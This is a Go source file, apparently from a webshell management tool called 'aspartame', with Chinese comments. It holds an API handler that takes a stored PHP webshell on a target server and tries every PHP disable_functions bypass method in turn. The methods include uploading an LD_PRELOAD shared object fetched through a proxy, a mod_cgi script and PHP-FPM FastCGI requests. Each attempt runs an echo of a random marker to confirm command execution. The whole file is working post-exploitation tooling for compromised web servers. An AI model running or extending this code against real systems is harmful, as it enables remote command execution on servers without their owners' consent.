// bypass_batch.go 批量测试 PHP disable_functions 手法：逐个用随机标记执行，返回真实可用结果。
// LD_PRELOAD 会自动经代理下载 .so 到 tools/bypass，再上传到目标随机名。
package api

import (
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"net/http"
	"strings"
	"time"

	"aspartame/internal/engine"
	"aspartame/internal/engine/bypass"
)

type bypassBatchResult struct {
	ID             string `json:"id"`
	Label          string `json:"label"`
	NeedsSO        bool   `json:"needsSO"`
	NeedsExtension bool   `json:"needsExtension"`
	Success        bool   `json:"success"`
	ElapsedMs      int64  `json:"elapsedMs"`
	Output         string `json:"output,omitempty"`
	Error          string `json:"error,omitempty"`
}

func (s *Server) handlePhpBypassBatch(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req struct {
		Name    string `json:"name"`
		Proxy   string `json:"proxy"`
		Trigger string `json:"trigger"`
		SOURL   string `json:"soURL"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	card := s.cardByName(w, r, strings.TrimSpace(req.Name))
	if card == nil {
		return
	}
	if !strings.EqualFold(strings.TrimSpace(card.Type), "PHP") {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "只有 PHP 卡片支持批量测试"})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 3*time.Minute)
	defer cancel()
	tid := transferID(r)

	var soRemote string
	var soErr error
	prepareSO := func() (string, error) {
		if soRemote != "" || soErr != nil {
			return soRemote, soErr
		}
		soRemote, soErr = s.prepareRemoteSO(ctx, card, req.SOURL, req.Proxy, tid)
		return soRemote, soErr
	}
	defer func() {
		if soRemote != "" {
			cctx, ccancel := context.WithTimeout(context.Background(), 20*time.Second)
			defer ccancel()
			_ = s.engine.Files().Delete(cctx, card, soRemote, false)
		}
	}()

	results := make([]bypassBatchResult, 0, len(bypass.AllMethods))
	for _, m := range bypass.AllMethods {
		res := bypassBatchResult{ID: m.ID, Label: m.Label, NeedsSO: bypass.MethodNeedsSO(m.ID),
			NeedsExtension: bypass.MethodNeedsExtensionSO(m.ID)}
		if m.ID == "m_dl" {
			res.Error = "需要与目标 PHP ABI 匹配的扩展，暂不支持"
			results = append(results, res)
			continue
		}
		if m.ProbeOnly {
			res.Error = "仅探测能力，不能执行命令"
			results = append(results, res)
			continue
		}
		var files []string
		switch {
		case res.NeedsSO:
			so, err := prepareSO()
			if err != nil {
				res.Error = err.Error()
				results = append(results, res)
				continue
			}
			files = []string{so}
		case bypass.MethodNeedsExtensionSO(m.ID):
			// 扩展 .so 必须由用户提供，不能使用默认 LD_PRELOAD 库。
			files = bypass.ParseFiles(card.BypassFiles)
			if len(files) == 0 || strings.TrimSpace(files[0]) == "" {
				res.Error = "需要先在卡片中导入与目标 PHP ABI 匹配的扩展 .so（导出 hello_world）"
				results = append(results, res)
				continue
			}
		case m.ID == "m_modcgi":
			// 固定脚本名：同一次批量测试期间反复写同一个文件。
			name := bypass.ModCgiScriptName(card.Name + "\x00" + card.URL + "\x00batch")
			files = []string{name, bypass.ModCgiScriptURL(card.URL, name)}
		case m.ID == "m_fpm":
			// 目标 shell 的表单字段名（密码）用于构造 FastCGI 请求体。
			files = []string{card.Password}
		}
		marker := "ASPARTAME_BATCH_" + strings.ToUpper(randToken(6))
		payload := bypass.BuildPayloadWith(m.ID, "echo "+marker, files, req.Trigger)
		start := time.Now()
		resp := s.engine.Exec(ctx, card, "", engine.ExecOptions{RawPayload: payload, Timeout: 20 * time.Second})
		res.ElapsedMs = time.Since(start).Milliseconds()
		if resp != nil {
			if resp.Err != nil {
				res.Error = resp.Err.Error()
			}
			if strings.Contains(resp.Body, marker) {
				res.Success = true
			} else {
				res.Error = firstNonEmpty(res.Error, clipText(strings.TrimSpace(resp.Body), 500))
			}
			res.Output = clipText(strings.TrimSpace(resp.Body), 800)
		} else {
			res.Error = "空响应"
		}
		results = append(results, res)
	}
	ok := 0
	for _, r := range results {
		if r.Success {
			ok++
		}
	}
	slog.Debug("bypass: 批量测试完成", "card", card.Name, "success", ok, "total", len(results))
	writeJSON(w, http.StatusOK, map[string]any{"success": true, "results": results, "passed": ok})
}
